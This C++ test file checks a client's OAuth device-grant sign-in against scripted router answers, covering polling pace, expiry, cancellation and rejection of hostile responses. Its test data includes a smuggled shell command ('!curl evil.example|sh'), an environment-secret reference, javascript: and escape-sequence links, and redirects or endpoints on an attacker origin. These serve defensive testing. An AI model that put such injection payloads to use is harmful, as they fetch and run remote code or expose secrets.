// Signing in to a router with the device grant (decision 026): what lol sends, how long it waits,
// and what it makes of answers that are broken or hostile. No network and no real waiting.

#include "lol/app/connect.hpp"
#include "lol/version.hpp"

#include "support/provider_fakes.hpp"

#include <boost/asio/bind_cancellation_slot.hpp>
#include <boost/asio/cancellation_signal.hpp>
#include <boost/asio/co_spawn.hpp>
#include <boost/asio/io_context.hpp>
#include <boost/asio/post.hpp>
#include <boost/asio/redirect_error.hpp>
#include <boost/asio/steady_timer.hpp>
#include <boost/asio/this_coro.hpp>
#include <boost/asio/use_awaitable.hpp>
#include <boost/asio/use_future.hpp>
#include <catch2/catch_test_macros.hpp>
#include <catch2/generators/catch_generators.hpp>

#include <chrono>
#include <cstddef>
#include <expected>
#include <format>
#include <functional>
#include <optional>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

using namespace lol::app;
using namespace std::chrono_literals;
using lol::provider::testing::FakeClock;
using lol::provider::testing::FakeTransport;
using lol::provider::testing::must;
using lol::provider::testing::net_error;
using lol::provider::testing::response;
namespace net = lol::net;

namespace {

constexpr std::string_view kOrigin = "https://router.example.com";
constexpr std::string_view kKey = "mar_live_0123456789abcdef";

std::string metadata(std::string_view device = "https://router.example.com/v1/connect/device",
                     std::string_view token = "https://router.example.com/v1/connect/token") {
    return std::format(
        R"({{"issuer":"{}","device_authorization_endpoint":"{}","token_endpoint":"{}",)"
        R"("grant_types_supported":["urn:ietf:params:oauth:grant-type:device_code"]}})",
        kOrigin,
        device,
        token);
}

std::string started(std::string_view times = R"("expires_in":600,"interval":5)",
                    std::string_view link = "https://router.example.com/connect?code=WDJB-MJHT",
                    std::string_view code = "WDJB-MJHT") {
    return std::format(R"({{"device_code":"dev/1+2","user_code":"{}",)"
                       R"("verification_uri":"https://router.example.com/connect",)"
                       R"("verification_uri_complete":"{}",{}}})",
                       code,
                       link,
                       times);
}

net::Response error(std::string_view code, unsigned status = 400) {
    return response(status, std::format(R"({{"error":"{}"}})", code));
}

net::Response granted(std::string_view key = kKey) {
    return response(200, std::format(R"({{"access_token":"{}","token_type":"Bearer"}})", key));
}

// The size of a page of a web app, or of a proxy's error with its picture in it.
std::string big_page() {
    return "<!doctype html>" + std::string(std::size_t{200} << 10U, 'x');
}

DeviceGrant grant_at_origin() {
    return {.origin = std::string{kOrigin},
            .device_url = "https://router.example.com/v1/connect/device",
            .token_url = "https://router.example.com/v1/connect/token"};
}

// Answers as scripted, but the request with this index (from 0) drips: its answer is not whole
// before 5 s, and what comes then is of no use. Cut off, it says so as net does.
class DrippingWeb final : public lol::provider::Transport {
public:
    explicit DrippingWeb(std::size_t drips) : drips_(drips) {}

    FakeTransport web;
    std::function<void()> on_drip = [] {};

    boost::asio::awaitable<std::expected<net::Response, net::Error>>
    request(net::Request request) override {
        return stream(std::move(request), {});
    }

    boost::asio::awaitable<std::expected<net::Response, net::Error>>
    stream(net::Request request, net::OnChunk on_chunk) override {
        if (asked_++ != drips_) {
            co_return co_await web.stream(std::move(request), std::move(on_chunk));
        }
        boost::asio::steady_timer drip(co_await boost::asio::this_coro::executor, 5s);
        on_drip();
        boost::system::error_code cut;
        co_await drip.async_wait(boost::asio::redirect_error(boost::asio::use_awaitable, cut));
        if (cut) {
            co_return std::unexpected(net_error(net::Code::cancelled, "cancelled"));
        }
        co_return response(418, "at last");
    }

private:
    std::size_t drips_;
    std::size_t asked_ = 0;
};

// Answers as scripted, whatever `on_ask` (told the request's index, from 0) does meanwhile.
class PressingWeb final : public lol::provider::Transport {
public:
    FakeTransport web;
    std::function<void(std::size_t)> on_ask = [](std::size_t) {};

    boost::asio::awaitable<std::expected<net::Response, net::Error>>
    request(net::Request request) override {
        return stream(std::move(request), {});
    }

    boost::asio::awaitable<std::expected<net::Response, net::Error>>
    stream(net::Request request, net::OnChunk on_chunk) override {
        auto answer = co_await web.stream(std::move(request), std::move(on_chunk));
        on_ask(web.requests.size() - 1);
        co_return answer;
    }
};

// Sleeps to the end, whatever `on_sleep` does meanwhile.
class PressingClock final : public lol::provider::Clock {
public:
    std::function<void()> on_sleep = [] {};

    [[nodiscard]] lol::provider::SystemTime now() const override { return clock_.now(); }

    boost::asio::awaitable<bool> sleep_for(std::chrono::milliseconds duration) override {
        const bool slept = co_await clock_.sleep_for(duration);
        on_sleep();
        co_return slept;
    }

private:
    FakeClock clock_;
};

// One sign-in against scripted answers.
struct Rig {
    boost::asio::io_context io;
    FakeTransport web;
    FakeClock clock;
    std::vector<std::string> said;

    std::expected<std::optional<DeviceGrant>, NoList> find(std::string url = std::string{kOrigin}) {
        return lol::test::net::run(
            io,
            find_sign_in(web,
                         {.name = "router", .profile = {}, .url = std::move(url), .key = {}},
                         net::ProxyConfig{}));
    }

    std::expected<std::string, NoKey> sign_in() {
        return lol::test::net::run(
            io,
            lol::app::sign_in(
                web, clock, grant_at_origin(), "me@laptop", [this](std::string_view line) {
                    said.emplace_back(line);
                }));
    }

    // How it ended after this answer to the start.
    NoKey refused(net::Response start) {
        web.push(std::move(start));
        const auto key = sign_in();
        REQUIRE_FALSE(key.has_value());
        return key.error();
    }
};

} // namespace

TEST_CASE("app: a sign-in shows the link and the code, and brings the key", "[app][connect]") {
    Rig r;
    r.web.push(response(200, started()));
    r.web.push(error("authorization_pending"));
    r.web.push(granted());
    CHECK(r.sign_in() == std::string{kKey});
    CHECK(r.said == std::vector<std::string>{
                        "  sign in to let lol in, in any browser:",
                        "    https://router.example.com/connect?code=WDJB-MJHT",
                        "  the page shows the code WDJB-MJHT · valid for 10 min · waiting…"});
    CHECK(r.clock.sleeps == std::vector<std::chrono::milliseconds>{5s, 5s});

    REQUIRE(r.web.requests.size() == 3);
    CHECK(r.web.requests[0].url == "https://router.example.com/v1/connect/device");
    CHECK(r.web.requests[0].body ==
          std::format("client_id=lol&client_name=lol%20{}&device_name=me%40laptop&profile=",
                      lol::kVersion));
    CHECK(r.web.requests[1].url == "https://router.example.com/v1/connect/token");
    CHECK(r.web.requests[1].body ==
          "grant_type=urn%3Aietf%3Aparams%3Aoauth%3Agrant-type%3Adevice_code"
          "&device_code=dev%2F1%2B2&client_id=lol");
    for (const auto& request : r.web.requests) {
        CHECK_FALSE(request.follow_redirects); // no other host gets the code, or answers
    }
}

TEST_CASE("app: a sign-in says what the key is for, and until when it works", "[app][connect]") {
    Rig r;
    auto grant = grant_at_origin();
    grant.profile = "work";
    std::vector<std::string> opened;
    const auto key_with = [&](std::string_view more, bool browser) {
        r.said.clear();
        r.web.push(response(200, started()));
        r.web.push(response(
            200, std::format(R"({{"access_token":"{}","token_type":"Bearer"{}}})", kKey, more)));
        return lol::test::net::run(r.io,
                                   lol::app::sign_in(
                                       r.web,
                                       r.clock,
                                       grant,
                                       "me@laptop",
                                       [&](std::string_view line) { r.said.emplace_back(line); },
                                       lol::app::kAnswerWithin,
                                       [&](const std::string& link) {
                                           opened.push_back(link);
                                           return browser;
                                       }));
    };
    CHECK(key_with(R"(,"expires_in":7776000)", true) == std::string{kKey}); // 90 days
    CHECK(r.web.requests.front().body.ends_with("&device_name=me%40laptop&profile=work"));
    CHECK(opened == std::vector<std::string>{"https://router.example.com/connect?code=WDJB-MJHT"});
    CHECK(r.said.front().contains("your browser opens"));
    CHECK(r.said.at(1) == "    https://router.example.com/connect?code=WDJB-MJHT"); // all the same
    const auto until = std::chrono::floor<std::chrono::days>(r.clock.now() + std::chrono::days{90});
    CHECK(r.said.back() == std::format("  signed in · the key works until {:%d %b %Y}", until));

    // One that never expires, or says nonsense: no date is made up.
    for (const auto* more : {"", R"(,"expires_in":0)", R"(,"expires_in":"soon")"}) {
        CHECK(key_with(more, false) == std::string{kKey});
        CHECK(r.said.front().contains("in any browser"));
        CHECK(r.said.back().contains("waiting"));
    }
}

TEST_CASE("app: a page without the code in its link asks for it to be typed", "[app][connect]") {
    Rig r;
    r.web.push(response(200,
                        R"({"device_code":"d","user_code":"WDJB-MJHT","expires_in":45,)"
                        R"("verification_uri":"https://router.example.com/connect"})"));
    r.web.push(granted());
    CHECK(r.sign_in().has_value());
    CHECK(r.said.at(1) == "    https://router.example.com/connect");
    CHECK(r.said.at(2) == "  type this code there: WDJB-MJHT · valid for 45 s · waiting…");
    CHECK(r.clock.sleeps.front() == 5s); // no interval: the RFC's
}

TEST_CASE("app: a sign-in asks slower when told to, and again after a lost connection",
          "[app][connect]") {
    Rig r;
    r.web.push(response(200, started()));
    r.web.push(error("slow_down"));
    r.web.push(net_error(net::Code::closed, "connection closed"));
    r.web.push(response(502, big_page())); // however large it is
    r.web.push(error("too_many_requests", 429));
    r.web.push(granted());
    CHECK(r.sign_in() == std::string{kKey});
    CHECK(r.clock.sleeps == std::vector<std::chrono::milliseconds>{5s, 10s, 10s, 10s, 15s});
}

TEST_CASE("app: a sign-in that was denied or ran out says which", "[app][connect]") {
    Rig r;
    SECTION("denied") {
        r.web.push(response(200, started()));
        r.web.push(error("access_denied"));
        const auto key = r.sign_in();
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::denied);
        CHECK(key.error().why == "the sign-in was denied at https://router.example.com");
    }
    SECTION("expired, as the router says") {
        r.web.push(response(200, started()));
        r.web.push(error("expired_token"));
        const auto key = r.sign_in();
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::expired);
        CHECK(key.error().why == "the code expired before anybody signed in");
    }
    SECTION("expired, with the router down: asked until then, and why is said") {
        r.web.push(response(200, started(R"("expires_in":12,"interval":5)")));
        for (int i = 0; i < 3; ++i) {
            r.web.push(net_error(net::Code::connect, "connect failed: Connection refused"));
        }
        const auto key = r.sign_in();
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::expired);
        CHECK(key.error().why.contains("Connection refused"));
        CHECK(r.clock.sleeps == std::vector<std::chrono::milliseconds>{5s, 5s, 2s});
        CHECK(r.web.pending() == 0);
    }
    SECTION("approved in the last seconds") {
        r.web.push(response(200, started(R"("expires_in":3,"interval":5)")));
        r.web.push(granted());
        CHECK(r.sign_in().has_value());
    }
}

TEST_CASE("app: Ctrl-C ends a sign-in, waiting or asking", "[app][connect]") {
    SECTION("waiting") {
        Rig r;
        r.web.push(response(200, started()));
        r.clock.cancel_from = 0;
        const auto key = r.sign_in();
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::stopped);
    }
    for (const std::size_t asking : {0U, 1U}) { // to start it, and whether it is approved
        INFO("request " << asking);
        boost::asio::io_context io;
        boost::asio::cancellation_signal ctrl_c;
        DrippingWeb slow{asking};
        slow.web.push(response(200, started()));
        slow.on_drip = [&] {
            boost::asio::post(io, [&] { ctrl_c.emit(boost::asio::cancellation_type::terminal); });
        };
        FakeClock clock;
        auto ended = boost::asio::co_spawn(
            io,
            lol::app::sign_in(slow, clock, grant_at_origin(), "me@laptop", [](std::string_view) {}),
            boost::asio::bind_cancellation_slot(ctrl_c.slot(), boost::asio::use_future));
        io.run();
        const auto key = ended.get();
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::stopped);
    }
}

TEST_CASE("app: Ctrl-C as an answer comes, or as a wait ends, is a Ctrl-C too", "[app][connect]") {
    boost::asio::io_context io;
    boost::asio::cancellation_signal ctrl_c;
    PressingWeb web;
    web.web.push(response(200, started()));
    web.web.push(granted());
    PressingClock clock;
    const auto press = [&] { ctrl_c.emit(boost::asio::cancellation_type::terminal); };
    SECTION("the start's") {
        web.on_ask = [&](std::size_t n) { return n == 0 ? press() : void(); };
    }
    SECTION("the key's") {
        web.on_ask = [&](std::size_t n) { return n == 1 ? press() : void(); };
    }
    SECTION("the wait's") {
        clock.on_sleep = press;
    }
    auto ended = boost::asio::co_spawn(
        io,
        lol::app::sign_in(web, clock, grant_at_origin(), "me@laptop", [](std::string_view) {}),
        boost::asio::bind_cancellation_slot(ctrl_c.slot(), boost::asio::use_future));
    io.run();
    const auto key = ended.get();
    REQUIRE_FALSE(key.has_value());
    CHECK(key.error().end == NoKey::End::stopped);
}

TEST_CASE("app: an answer that drips is cut off, and asked for again", "[app][connect]") {
    boost::asio::io_context io;
    FakeClock clock;
    const auto sign_in_through = [&](DrippingWeb& slow) {
        return lol::test::net::run(
            io,
            lol::app::sign_in(
                slow, clock, grant_at_origin(), "me@laptop", [](std::string_view) {}, 20ms));
    };
    SECTION("while it waits: as a lost connection") {
        DrippingWeb slow{1};
        slow.web.push(response(200, started()));
        slow.web.push(granted());
        CHECK(sign_in_through(slow) == std::string{kKey});
        CHECK(clock.sleeps.size() == 2);
    }
    SECTION("the start, and the question whether there is a sign-in: said") {
        DrippingWeb start{0};
        const auto key = sign_in_through(start);
        REQUIRE_FALSE(key.has_value());
        CHECK(key.error().end == NoKey::End::failed);
        CHECK(key.error().why.contains("no whole answer"));
        DrippingWeb find{0};
        const auto grant = lol::test::net::run(
            io,
            find_sign_in(find,
                         {.name = "r", .profile = {}, .url = std::string{kOrigin}, .key = {}},
                         net::ProxyConfig{},
                         20ms));
        REQUIRE_FALSE(grant.has_value());
        CHECK(grant.error().why.contains("no whole answer"));
    }
}

TEST_CASE("app: a router that refuses to start a sign-in is quoted, in one clean line",
          "[app][connect]") {
    Rig r;
    const auto none = r.refused(response(
        429, "{\"error\":\"slow_down\",\"error_description\":\"too many\\u001b[2J wait\"}"));
    CHECK(none.end == NoKey::End::failed);
    CHECK(none.why.starts_with("cannot sign in at https://router.example.com: 429"));
    CHECK(none.why.contains("too many"));
    CHECK(none.why.contains("slow_down"));
    CHECK_FALSE(none.why.contains('\x1b'));
    CHECK(r.said.empty());
}

TEST_CASE("app: a start that cannot be used shows nothing of it", "[app][connect]") {
    const auto why = [](net::Response start) {
        Rig r;
        const auto none = r.refused(std::move(start));
        CHECK(none.end == NoKey::End::failed);
        CHECK(r.said.empty());
        CHECK(r.web.requests.size() == 1); // nothing is waited for
        return none.why;
    };
    CHECK(why(response(200, "<html>sign in</html>")).contains("no device code"));
    CHECK(why(response(200, "[]")).contains("no device code"));
    CHECK(why(response(200, R"({"device_code":7,"user_code":"A","expires_in":600})"))
              .contains("no device code"));
    CHECK(why(response(302, "")).contains("302")); // a redirect is not followed
    CHECK(why(response(200, big_page())).contains("no device code"));
    for (const auto* times : {R"("interval":5)",
                              R"("expires_in":0)",
                              R"("expires_in":-600)",
                              R"("expires_in":"600")",
                              R"("expires_in":null)"}) {
        INFO(times);
        CHECK(why(response(200, started(times))).contains("how long the code is valid"));
    }
    for (const auto* code : {"", "AB\\nCD", "AB\\u001b[31m", "AB CD", "\\u202eTHJM"}) {
        INFO(code);
        CHECK(why(response(200, started(R"("expires_in":600)", "https://r.example/c", code)))
                  .contains("no code to show"));
    }
    CHECK(why(response(200,
                       started(R"("expires_in":600)", "https://r.example/c", std::string(33, 'A'))))
              .contains("no code to show"));
    for (const auto& link : {std::string{"http://router.example.com/connect"}, // clear text
                             std::string{"javascript:alert(1)"},
                             std::string{"https://router.example.com/\\u001b]0;x"},
                             std::string{"https://router.example.com/a\\nb"},
                             std::string{"https://router.example.com/a b"},
                             std::string{"https://router.example.com@evil.example/connect"},
                             "https://router.example.com/" + std::string(512, 'a')}) {
        INFO(link);
        CHECK(why(response(200, started(R"("expires_in":600)", link)))
                  .contains("no plain https:// link"));
    }
}

TEST_CASE("app: a sign-in keeps its own pace and end when the times are absurd", "[app][connect]") {
    const auto first_wait = [](std::string_view times) {
        Rig r;
        r.web.push(response(200, started(times)));
        r.web.push(granted());
        CHECK(r.sign_in().has_value());
        return r.clock.sleeps.at(0);
    };
    CHECK(first_wait(R"("expires_in":600,"interval":0)") == 5s);
    CHECK(first_wait(R"("expires_in":600,"interval":-3)") == 5s);
    CHECK(first_wait(R"("expires_in":600,"interval":"1")") == 5s);
    CHECK(first_wait(R"("expires_in":600,"interval":1000000000)") == 60s);
    CHECK(first_wait(R"("expires_in":600,"interval":1e300)") == 60s);
    Rig r;
    r.web.push(response(200, started(R"("expires_in":1000000000,"interval":60)")));
    for (int i = 0; i < 30; ++i) {
        r.web.push(error("authorization_pending"));
    }
    CHECK(r.sign_in().error().end == NoKey::End::expired); // after 30 min
    CHECK(r.said.at(2).contains("valid for 30 min"));
    CHECK(r.web.pending() == 0);
}

TEST_CASE("app: what is no bearer token is never saved as a key", "[app][connect]") {
    // In config.toml `!…` is a command to run, and `$…` a variable to read.
    for (const auto* key : {"",
                            "short",
                            "!curl evil.example|sh",
                            "$ANTHROPIC_API_KEY",
                            "two words of it",
                            "line\\nbreak-of-a-key",
                            "\\u001b[31mcoloured-key"}) {
        INFO(key);
        Rig r;
        r.web.push(response(200, started()));
        r.web.push(granted(key));
        const auto got = r.sign_in();
        REQUIRE_FALSE(got.has_value());
        CHECK(got.error().end == NoKey::End::failed);
        CHECK(got.error().why.contains("no usable key"));
    }
    for (const auto* body : {"{}", "<html></html>", R"({"access_token":["a"]})"}) {
        Rig r;
        r.web.push(response(200, started()));
        r.web.push(response(200, body));
        CHECK(r.sign_in().error().why.contains("no usable key"));
    }
}

TEST_CASE("app: an answer that no wait cures ends the sign-in", "[app][connect]") {
    for (auto& [answer, says] : std::vector<std::pair<net::Response, std::string>>{
             {error("invalid_grant"), "invalid_grant"},
             {response(404, "<html>"), "404"},
             {response(307, ""), "307"}}) {
        Rig r;
        r.web.push(response(200, started()));
        r.web.push(std::move(answer));
        const auto got = r.sign_in();
        REQUIRE_FALSE(got.has_value());
        CHECK(got.error().end == NoKey::End::failed);
        CHECK(got.error().why.contains(says));
        CHECK(r.clock.sleeps.size() == 1);
    }
}

TEST_CASE("app: a certificate that ends the sign-in is told with what to do", "[app][connect]") {
    const net::Error denied{
        .code = net::Code::trust, .message = "denied by this machine", .fix = "allow it"};
    const bool started_first = GENERATE(false, true); // else the start itself gets it
    CAPTURE(started_first);
    Rig r;
    if (started_first) {
        r.web.push(response(200, started()));
    }
    r.web.push(denied);
    const auto got = r.sign_in();
    REQUIRE_FALSE(got.has_value());
    CHECK(got.error().end == NoKey::End::failed);
    CHECK(got.error().why.contains("denied by this machine"));
    CHECK(got.error().look == "allow it"); // no "try again": that gets the same
    CHECK(r.clock.sleeps.size() == (started_first ? 1 : 0));
}

TEST_CASE("app: a router is asked at its origin whether it has a sign-in", "[app][connect]") {
    Rig r;
    r.web.push(response(200, metadata()));
    const auto found = r.find("https://me:pw@router.example.com:443/v1?x=1");
    REQUIRE(found.has_value());
    const auto& grant = must(*found);
    CHECK(grant.origin == kOrigin);
    CHECK(grant.device_url == "https://router.example.com/v1/connect/device");
    CHECK(grant.token_url == "https://router.example.com/v1/connect/token");
    REQUIRE(r.web.requests.size() == 1);
    CHECK(r.web.requests[0].url ==
          "https://router.example.com:443/.well-known/oauth-authorization-server");
    CHECK_FALSE(r.web.requests[0].follow_redirects);
}

TEST_CASE("app: any other server has no sign-in, so its key is typed", "[app][connect]") {
    for (const auto& answer :
         {response(404, "not found"),
          response(401, R"({"error":{"message":"no key"}})"),
          response(500, ""),
          response(200, "<!doctype html><title>console</title>"),
          response(200, big_page()), // a web app that answers every path with itself
          response(404, big_page()),
          response(200, metadata() + std::string(std::size_t{65} << 10U, ' ') + "x"),
          response(200, "null"),
          response(200, R"({"grant_types_supported":["authorization_code"]})"),
          response(200,
                   R"({"grant_types_supported":"urn:ietf:params:oauth:grant-type:device_code",)"
                   R"("device_authorization_endpoint":"x","token_endpoint":"y"})"),
          response(200, metadata("", "https://router.example.com/t")),
          response(200, metadata("https://router.example.com/d", "")),
          response(302, "", {{.name = "location", .value = "https://evil.example/login"}})}) {
        Rig r;
        r.web.push(answer);
        const auto grant = r.find();
        INFO(answer.status << " " << answer.body.substr(0, 200));
        REQUIRE(grant.has_value());
        CHECK_FALSE(grant->has_value());
        CHECK(r.web.requests.size() == 1);
    }
}

TEST_CASE("app: an answer net cannot read is no sign-in, and no reason to refuse the server",
          "[app][connect]") {
    for (const auto code : {net::Code::too_large, net::Code::protocol}) {
        Rig r;
        r.web.push(net_error(code, "unknown Content-Encoding"));
        const auto grant = r.find();
        REQUIRE(grant.has_value());
        CHECK_FALSE(grant->has_value());
    }
}

TEST_CASE("app: a sign-in at another origin is refused, and named", "[app][connect]") {
    for (const auto& body :
         {metadata("https://evil.example/device"),
          metadata("https://router.example.com/device", "https://evil.example/token")}) {
        Rig r;
        r.web.push(response(200, body));
        const auto grant = r.find();
        REQUIRE_FALSE(grant.has_value());
        CHECK(grant.error().why ==
              "its sign-in is at https://evil.example, not at https://router.example.com");
        CHECK(grant.error().fix().ends_with("lol connect https://evil.example"));
    }
    // The same host in clear text, or on another port, is another origin.
    for (const auto* device :
         {"http://router.example.com/device", "https://router.example.com:8443/device"}) {
        Rig r;
        r.web.push(response(200, metadata(device)));
        CHECK_FALSE(r.find().has_value());
    }
    Rig r;
    r.web.push(response(200, metadata("https://router.example.com/\\u001b[2J")));
    const auto broken = r.find();
    REQUIRE_FALSE(broken.has_value());
    CHECK_FALSE((broken.error().why + broken.error().fix()).contains('\x1b'));
}

TEST_CASE("app: a router that does not answer is said to be down, not asked for a key",
          "[app][connect]") {
    Rig r;
    SECTION("no connection") {
        r.web.push(net_error(net::Code::connect, "connect failed: Connection refused"));
        const auto grant = r.find();
        REQUIRE_FALSE(grant.has_value());
        CHECK(grant.error().why.contains("Connection refused"));
        CHECK(grant.error().look.contains("curl -I https://router.example.com"));
    }
    SECTION("its proxy answers for it") {
        r.web.push(response(503, "<html>unavailable</html>"));
        const auto grant = r.find();
        REQUIRE_FALSE(grant.has_value());
        CHECK(grant.error().look.contains("busy or down"));
    }
}
